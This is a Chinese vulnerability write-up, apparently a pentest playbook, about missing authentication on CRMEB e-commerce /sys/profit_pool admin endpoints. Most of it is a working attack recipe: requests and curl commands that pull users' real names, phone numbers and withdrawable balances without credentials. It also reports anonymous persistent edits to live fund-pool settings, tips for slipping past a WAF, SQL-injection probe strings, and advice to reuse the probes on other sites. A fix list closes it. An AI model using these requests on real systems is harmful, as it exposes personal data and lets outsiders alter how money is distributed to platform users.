# CRMEB /sys/profit_pool 整组读写接口缺失鉴权

> 同根因的相邻条目：`crmeb-sys-profit-pool-unauth-config-overview`（读配置 + 无鉴权 release/trigger）、
> `crmeb-sys-profit-pool-equity-users-unauth-bulk-pii-export`（仅用户导出点的深度展开）。
> 本条是**整组读写面**的总览与写侧判据，含负控与操作纪律。
>
> 2026-11-10 task#139 finding#98 补充（本条增量）：`POST /sys/profit_pool/config` 不只是「同值幂等能过」，
> **改值后 GET 能读到新值并持久化**（release_rate 25→25.01、visible_threshold 100→101，随后复原）。
>
> 2026-11-10 task#139 finding#108 补充（本条增量）：同组 `user_point/lst`、`user_point/total_lst`
> 两个用户积分账本接口同样零鉴权，可导出全量用户姓名/手机号/消费额/推广·商户·佣金积分/可提现积分。
>
> 2026-11-11 task#286 finding#648 补充（本条增量）：写面不止 `/config` —— `POST /sys/profit_pool/user_point/sync`
> 未登录、任意 body（含畸形 JSON）返回 `{"status":400,"message":"同步功能已停用：盈利池数据由后台手工维护，不再从订单重算。"}`
> 这种**业务提示**而不是「请登录」/401/302，说明该 POST 同样没挂会话中间件（该功能业务上已停用，无副作用，
> 可安全用作「写方法整组漏挂」的第二枚证据）。同一轮还确认 `POST /config` 对畸形 JSON、空体、未知字段
> 三种 body 一律回「保存成功」，写后回读配置 DIFF=NO CHANGE（no-op）。

## 1. 适用面与前置

- CRMEB（PHP）电商/分销系统，后台管理路由前缀 `/sys`（adminapi）。
- 站点在 `/sys/profit_pool` 下有二开「权益池 / 资金池 / 分销返佣」模块，特征字段：
  `pool_target`、`rebate_rate`、`release_rate`、`visible_threshold`、`consume_value_ratio`、
  `round_targets`、`daily_issue_enabled`、`cv_convert_enabled`、`pool_current`。
- 前端入口常见 `/equity_pool/admin/equity_pool_overview.html`、`equity_pool_users.html`；
  这些页面自身就以无 Token 方式请求本组接口（前端也没做鉴权兜底）。
- **无需账号、Cookie、Token、Authorization。**
- 建议 `--noproxy '*'` 直连源站 443：本地代理会改源 IP/回包，容易把 WAF 拦截误判为「接口不存在」。

## 2. 写 vs 读的清单（实测）

| 路由 | 方法 | 无凭据结果 | 定性 |
|---|---|---|---|
| `/sys/profit_pool/equity_users` | GET | 200，count=65，63 个明文手机号 | 批量 PII 导出 |
| `/sys/profit_pool/user_point/lst` | GET | 200，count=67，uid/phone/consume_amount/spread_points/merchant_points/commission_points | 用户积分账本 PII 导出 |
| `/sys/profit_pool/user_point/total_lst` | GET | 200，count=67，nickname 真实姓名 + 明文手机号 + unreleased/total_points（可提现积分） | PII + 可提现权益账本导出 |
| `/sys/profit_pool/user/op_lst` | GET | 200，14 条余额操作流水 | 资金流水泄露 |
| `/sys/profit_pool/equity_points` | GET | 200 | 积分明细泄露 |
| `/sys/profit_pool/overview` | GET | 200，config + 经营统计 | 后台专属数据泄露 |
| `/sys/profit_pool/config` | GET | 200，资金池参数 | 配置泄露 |
| `/sys/profit_pool/config` | POST | 200 `{"status":200,"message":"保存成功"}`（空体/畸形 JSON/未知字段皆然）；**改值后回读到新值** | **无鉴权持久化写** |
| `/sys/profit_pool/user_point/sync` | POST | 400「同步功能已停用：盈利池数据由后台手工维护，不再从订单重算。」 | **越过鉴权进入业务**（功能停用，无副作用） |
| `/sys/profit_pool/user/grant_consume` | POST | 400「请选择用户」 | **越过鉴权进入业务** |
| `/sys/profit_pool/user/release_single`/`freeze`/`unfreeze` | POST | 400 同上 | 同上 |
| `/sys/profit_pool/user/op_undo` | POST | 400「参数错误」 | 同上 |
| `/sys/profit_pool/inviter/*` | GET | 400「请登录」 | 该子路由鉴权正常 |
| `/sys/system/admin/lst` 等其它 /sys 接口 | GET | 400「请登录」 | 负控，全站鉴权正常 |

## 3. 复现步骤

### 3.1 PII 导出（只读，核心证据）

```
GET /sys/profit_pool/equity_users?page=1&limit=1000 HTTP/2
Host: <target>
User-Agent: curl/8.x
Accept: */*
```

```
HTTP/2 200   (实测 25,990 字节 无 Cookie/Token)
{"status":200,"message":"success","data":{
  "count":65,
  "list":[{
    "uid":10008,
    "nickname":"155****4111",       // 昵称已打码
    "phone":"138********",          // ← phone 字段完整 11 位明文
    "consume_value":18279.3,
    "mer_id":39,
    "mer_name":"<MERCHANT_A>",      // 所属商户
    "inviter_uid":10007,            // 邀请上下线
    "wallet_total":0,"frozen_total":0,"account_frozen":0,
    "order_count":5,"last_time":"<TS>"
  }, ... ]}}
```

- `limit` 实测可到 1000，一次取回全部；`count` 与 `list` 长度一致即无需翻页。

### 3.2 余额操作流水

```
GET /sys/profit_pool/user/op_lst?limit=500 HTTP/2
Host: <target>
```

```
HTTP/2 200   (4,832 字节)
{"status":200,"message":"success","data":{"list":[
  {"id":18,"uid":10008,"op_type":"unfreeze",
   "before_cv":"0.00","after_cv":"0.00","admin_id":0,"remark":"...","time":"<TS>"}
]}}
```

返回 `grant_cv` / `freeze` / `unfreeze` / `release_points` 等操作历史，含操作前后余额与操作管理员。

### 3.3 写权限证明（分两档，A 档优先）

#### 3.3.A 同值幂等（零副作用，默认做法）

1. 先 `GET /sys/profit_pool/config` 记录当前值。
2. 原样回传：

```
POST /sys/profit_pool/config HTTP/2
Host: <target>
Content-Type: application/json

{"pool_target":1,"rebate_rate":30,"distribute_amount":0,"daily_issue_enabled":0,
 "daily_issue_rate":5,"round_targets":"[1,2,4,...,67108864]","release_rate":25,
 "visible_threshold":100,"consume_value_ratio":5,"cv_convert_enabled":0,
 "cv_convert_ratio":5,"legacy_cv_release":0}
```

```
HTTP/2 200
{"status":200,"message":"保存成功"}
```

3. 再 `GET /config` 逐字段比对：未变 ⇒ 写权限存在且本次无业务副作用。

补充判据：**空 body** `POST /sys/profit_pool/config  {}` 同样返回 `{"status":200,"message":"保存成功"}`
——说明控制器连参数级校验都没有，鉴权中间件也不在。但「空 body 也 success」只能证明路由可达，
证明**落库写入**必须靠下一步的回读。

三种无副作用 body 实测（task#286 finding#648，均 200 保存成功）：
`{"__probe":`（畸形 JSON）、空体（`Content-Length: 0`）、`{"__unknown_probe__":"1"}`（未知字段）；
写后回读 release_rate=25 / rebate_rate=30 / pool_target=1 / pool_current=0，与基线 DIFF=NO CHANGE。

#### 3.3.B 最小可逆改值（需要「真实持久化」铁证时用）

纪律：只动**比例类字段的末位**（±0.01），一次一个字段，改完立刻复原并复核。绝不改 `pool_target`、
`round_targets`、`daily_issue_enabled` 等会改变发放行为的字段。

```bash
# 1) 基线
curl -sS --noproxy '*' -H 'Accept: application/json' \
  'https://<target>/sys/profit_pool/config' > before.json

# 2) 全量回传，仅 release_rate 25 → 25.01
curl -sS --noproxy '*' -X POST 'https://<target>/sys/profit_pool/config' \
  -H 'Content-Type: application/json' --data-binary @body_changed.json

# 3) 回读（关键判据）
curl -sS --noproxy '*' 'https://<target>/sys/profit_pool/config'   # 期望 "release_rate":25.01
```

body_changed.json（字段集合照 GET 回包原样抓，别手写漏字段）：

```json
{"pool_target":1,"pool_base":0,"distribute_amount":0,"daily_issue_enabled":0,
 "daily_issue_rate":5,
 "round_targets":"[1,2,4,8,16,32,64,128,256,512,1024,2048,4096,8192,16384,32768,65536,131072,262144,524288,1048576,2097152,4194304,8388608,16777216,33554432,67108864]",
 "release_rate":25.01,"visible_threshold":100,"rebate_rate":30,"consume_value_ratio":5,
 "cv_convert_enabled":0,"cv_convert_ratio":5,"legacy_cv_release":0}
```

实测回显：

```
POST → HTTP/2 200 {"status":200,"message":"保存成功"}
GET  → "release_rate":25.01   （写前 25）   ← 持久化写入成立
```

同法对 `visible_threshold` 100→101 亦生效。随后立即用 25 复原：

```
POST 全量 body（release_rate:25） → 保存成功
GET  → "release_rate":25,"visible_threshold":100   （全字段复原）
```

> 业务影响说明：`pool_current=0` 且 `pool_target=1` 期间，比例再大也不会发生实际释放，
> 所以本次改值属「潜在影响、当期无钱动」。但这只取决于池内余额，不改变「未认证者可改参数」的定性。

### 3.4 业务写接口的「越过鉴权」判据

鉴权生效时返回 `{"status":400,"message":"请登录"}`；一旦返回的是**参数/业务校验错误**，
说明请求已穿过中间件到达控制器，漏洞成立。

```
POST /sys/profit_pool/user/grant_consume  {"uid":0,"amount":0,"remark":"probe"}
→ {"status":400,"message":"请选择用户"}
```

`release_single` / `freeze` / `unfreeze` 用 `uid=0` 同法；`op_undo` 用 `{"id":0}` → `{"status":400,"message":"参数错误"}`。
**严禁填真实 uid + 有效金额**，会直接改动生产资金。

第二个写路由（task#286 finding#648 增量，零副作用、可随时复测）：

```
POST /sys/profit_pool/user_point/sync HTTP/2
Host: <target>
Content-Type: application/json

{"__probe":
```

```
HTTP/2 200
{"status":400,"message":"同步功能已停用：盈利池数据由后台手工维护，不再从订单重算。"}
```

这条比 `grant_consume` 更安全：返回的是「功能已停用」的固定业务提示，即使请求体正确也不会真正执行同步，
可用来在任意同类站点上一次性判定「写方法没挂中间件」。

### 3.5 用户积分账本 / 可提现积分（finding#108 增量）

```
GET /sys/profit_pool/user_point/lst?page=1&limit=5 HTTP/2
Host: <target>
Accept: application/json
```
（无 Cookie，无 X-Token）

```
HTTP/2 200
{"status":200,"message":"success","data":{"count":67,"list":[
  {"uid":10008,"nickname":"155****4111","phone":"155********",
   "consume_amount":"20168.00","spread_points":"18239.01"},
  {"uid":1122,"nickname":"<NAME_A>","phone":"153********",
   "consume_amount":"20004.00","commission_points":"0.06"}
]}}
```

```
GET /sys/profit_pool/user_point/total_lst?page=1&limit=5 HTTP/2
Host: <target>
```

```
HTTP/2 200
{"status":200,"data":{"count":67,"list":[
  {"uid":1127,"nickname":"<NAME_B>","phone":"157********","unreleased":90000,"total_points":90000},
  {"uid":1125,"nickname":"<NAME_C>","phone":"185********"}
]}}
```

判读要点：

- 两个接口属同一 `/sys/profit_pool` 路由组，同样漏挂鉴权；字段是 CRMEB 原生积分账本
  （`consume_amount`、`spread_points`、`merchant_points`、`commission_points`）与可提现积分
  （`unreleased`、`total_points`），与 `equity_users` 的消费值/商户/邀请关系互补。
- 对账：`uid=10008`（`grant_consume` 测试对象）与 `uid=1122`（`/score` 测试对象）在结果中重复出现且
  phone 与既有实测一致 ⇒ 非伪造数据、非空壳接口。
- `count=67` 与 `equity_users` 的 `count=65` **不是同一集合**（积分账本含撤销/更早用户），
  不能互相替代，做全量 PII 统计时两个都要取。
- `nickname` 里的 `155****4111` 是昵称打码，明文在 `phone` 字段；但 `total_lst` 的 nickname 亦有
  未打码的真实姓名，属姓名 + 手机号组合泄露。

## 4. 负控（必做）

```
GET /sys/user/detail/1                          → {"status":400,"message":"请登录"}
GET /sys/system/admin/lst?page=1&limit=5        → {"status":400,"message":"请登录"}
GET /sys/system/attachment/lst                  → {"status":400,"message":"请登录"}
GET /sys/config/setting/lst                     → {"status":400,"message":"请登录"}
GET /sys/system/merchant/lst                    → {"status":400,"message":"请登录"}
GET /sys/member_spec/profile/lst?page=1&limit=10 → {"status":400,"message":"请登录"}
GET /sys/system/merchant/password/form/1        → {"status":400,"message":"请登录"}
GET /sys/profit_pool/inviter/logs               → {"status":400,"message":"请登录"}
```

只有「其它 /sys 拦、profit_pool 主路由不拦」，才能定性为该路由组独立漏挂鉴权，
而不是全站无鉴权 / 伪造的 success 包。

## 5. 判据速记

| 现象 | 结论 |
|---|---|
| 200 + `status:200` + list 含明文 phone | 非预期导出成立 |
| 200 + `user_point/lst` 或 `total_lst` 返回 count/list 含 phone、unreleased | 积分账本/可提现权益泄露成立 |
| POST /config 空体/畸形 JSON → `保存成功` | 路由可达且无鉴权、无参数校验（弱证据，需回读补强） |
| POST /config 同值 → `保存成功` 且写后未变 | 非预期写成立（零副作用取证） |
| POST /config 改值 → GET 回读到新值 | **持久化写入成立（最强证据）** |
| POST /user_point/sync → 「同步功能已停用」 | 写路由无鉴权，漏洞成立（无副作用） |
| 改值后 GET 仍是旧值 | 写入被拦/被缓存/字段名不符，回到 3.3.A 用同值重测 |
| 写接口 → 「请选择用户 / 参数错误」 | 已越过鉴权，漏洞成立 |
| 写接口 → 「请登录」 | 该路由已修，版本/二开方式不同 |
| 404 | 部署无此模块，换目标，别硬套 |
| 200 但 count=0 / data 全 0 | 接口通但业务未配置，情报价值低 |
| 403 / 302 跳登录 | 前置网关或已改版，重核前缀 |

## 6. 失败常见原因

- 用了本地代理（HTTP_PROXY）导致源 IP 变化被 WAF 拦成 403/空包 —— 加 `--noproxy '*'`。
- 路由名猜错：二开模块用 `equity_users`、`user_point/lst`、`user_point/total_lst`、`user_point/sync`（下划线），
  CRMEB 原生多为 `/lst`；`/sys/user/lst` 返回「接口不存在」属正常，不能当负控。
- 把 `nickname` 的 `155****4111` 当成手机号已脱敏 → 必须看 `phone` 字段，那里才是明文。
- 认为 `user_point/lst` 的 67 条应等于 `equity_users` 的 65 条 → 两个接口数据集不同，少几条不是被截断。
- `user/search` 忽略 `page/limit`，每关键词最多 15~18 条，需按手机号前缀 130..199 多轮去重。
- 改值 POST 只发改动的单个字段（如仅 `{"release_rate":25.01}`）—— 该控制器按「全量对象」保存，
  漏字段会被写成默认值/0，反而制造业务副作用。**必须先 GET 拿全量 body 再改一个字段。**
- 只凭 POST 返回「保存成功」就下结论 —— 该接口对空 body 也返回成功，必须 GET 回读。
- 站改版后字段名变化（如 `release_rate` → `releaseRate`）：以 GET /config 的返回键名为准。

## 7. 注入面（阴性，勿重复尝试）

```
keyword=abc'                → 200, count=0, 0.10s
keyword=1' AND SLEEP(3)-- - → 200, 0.11s（基线 0.097s）
```

无报错、无延时 ⇒ 参数化查询，无 SQL 注入，不能经此转命令执行。本模块亦无 upload/命令执行 action。
`user_point/lst`、`user_point/total_lst` 的 `page/limit` 为整数型分页参数，未观察到报错型注入。

## 8. 影响

- 生产环境 60+ 名高价值客户的实名手机号 + 消费能力 + 商户归属 + 邀请关系链 + 积分账本批量泄露（敏感个人信息）。
- `user_point/total_lst` 的 `unreleased` / `total_points` 直接对应**可提现积分余额**，比 `equity_users` 更直接指向「可出钱」的结果；
  零凭据可据此定位高余额账号，作为后续资金类验证的目标筛选依据。
- 资金池参数（释放比例、返佣比例、日发放率、轮次目标、可见阈值）可被匿名**持久化篡改**；
  结合 `grant_consume`/`release_single`/`freeze`，理论上可无鉴权增减任意用户余额、冻结账户。
- 改 `release_rate`/`daily_issue_rate` 后，下一次池内跨轮次即按被篡改比例向全平台分配资金；
  篡改 `rebate_rate` 直接改动分销返佣分成。这是**跨用户的资金分配权**，不属于单个账号的自损操作。

## 9. 修复建议

1. `/sys/profit_pool` 路由组统一挂 CRMEB 管理员鉴权中间件，与 `/sys/order`、`/sys/system` 对齐；
2. `equity_users` / `user_point/lst` / `user_point/total_lst` 的手机号与姓名一律脱敏，导出走独立带审计接口；
3. 资金类写接口（config/user_point sync/grant_consume/release_single/freeze/op_undo）加二次确认 + 操作审计 + 幂等令牌；
4. `limit` 设上限（≤100）并限频；
5. config 保存做字段白名单校验（当前空 body / 畸形 JSON 也返回成功）。

## 10. 操作纪律

- 只读取证优先；写侧默认只用「同值幂等 POST /config」「POST /user_point/sync（业务已停用）」和 `uid=0/id=0` 的空参数探测。
- 需要「真实写入」铁证时才用 3.3.B，且：单字段、±0.01、改后立即 GET 回读、立即复原、复原后再回读。
- 绝不改 `pool_target`、`round_targets`、`daily_issue_enabled`，绝不填真实 uid + 金额。
- 落盘前对手机号、姓名、商户名做脱敏。